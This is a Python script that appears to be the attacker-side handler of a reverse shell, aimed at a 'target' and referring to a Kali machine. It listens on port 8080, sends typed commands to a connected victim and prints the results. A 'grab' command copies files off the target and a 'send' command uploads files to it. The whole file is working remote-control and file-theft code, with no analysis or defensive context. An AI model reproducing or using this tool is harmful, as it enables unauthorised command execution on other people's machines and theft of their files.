import socket
import os

def transfer(conn, command):
    if 'send' in command:
        try:
            # Format: send*path*name
            parts = command.split("*")
            if len(parts) != 3:
                print("[-] Format error. Use: send*<kali_path>*<target_name>")
                return

            path = parts[1]
            fileName = parts[2]

            if os.path.exists(path):
                print(f"[+] Sending {path}...")
                with open(path, 'rb') as f:
                    packet = f.read(5000)
                    while len(packet) > 0:
                        conn.send(packet)
                        packet = f.read(5000)
                # CRITICAL: Always send DONE so the client stops waiting
                conn.send('DONE'.encode())
                print("[+] Transfer complete.")
            else:
                # Inform the client the file wasn't found so it can stop waiting
                conn.send('File not found'.encode())
                print(f"[-] Error: {path} does not exist on Kali.")
        except Exception as e:
            print(f"[-] Send error: {e}")
            conn.send('DONE'.encode()) # Backup to release the client

    elif 'grab' in command:
        try:
            parts = command.split("*")
            path = parts[1]
            fileName = os.path.basename(path) 
            with open(f"downloaded_{fileName}", 'wb') as f:
                while True:
                    bits = conn.recv(5000)
                    if bits.endswith('DONE'.encode()):
                        f.write(bits[:-4])
                        print(f"[+] {fileName} received.")
                        break
                    if 'File not found'.encode() in bits:
                        print("[-] Target reported: File not found.")
                        break
                    f.write(bits)
        except Exception as e:
            print(f"[-] Grab error: {e}")

def connect():
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1) # Helps restart faster
    s.bind(("0.0.0.0", 8080))
    s.listen(1)
    print("[+] Waiting for connection...")
    
    conn, addr = s.accept()
    print(f"[+] Connected to {addr}")

    while True:
        try:
            command = input("Shell> ")
            if not command.strip():
                continue

            if 'terminate' in command:
                conn.send('terminate'.encode())
                conn.close()
                break
            
            elif 'grab' in command or 'send' in command:
                conn.send(command.encode())
                transfer(conn, command)
            
            else:
                conn.send(command.encode())
                # Standard response handling
                print(conn.recv(5000).decode())
        except Exception as e:
            print(f"[-] Connection Lost: {e}")
            break

if __name__ == "__main__":
    connect()
